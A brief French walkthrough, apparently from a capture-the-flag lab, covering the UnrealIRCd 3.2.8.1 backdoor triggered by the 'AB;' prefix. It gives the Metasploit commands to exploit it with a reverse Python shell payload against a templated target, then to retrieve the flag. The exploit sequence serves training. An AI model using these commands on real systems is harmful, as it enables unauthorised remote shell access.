UnrealIRCd 3.2.8.1 a subi la même histoire que vsftpd 2.3.4 : une porte dérobée introduite directement dans le code
source distribué, entre novembre 2009 et juin 2010. Toute ligne IRC commençant par `AB;` fait exécuter le reste comme
une commande shell.

```
msf6 > use exploit/unix/irc/unreal_ircd_3281_backdoor
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set RHOSTS {{ box.main.host }}
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set PAYLOAD cmd/unix/reverse_python
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > set LHOST eth0
msf6 exploit(unix/irc/unreal_ircd_3281_backdoor) > exploit
```

Comme pour vsftpd, `cmd/unix/reverse_python` fonctionne contre cette cible sans outil supplémentaire. Une fois le
shell obtenu (`sessions -i <id>`), le flag est dans le dossier personnel de l'utilisateur.
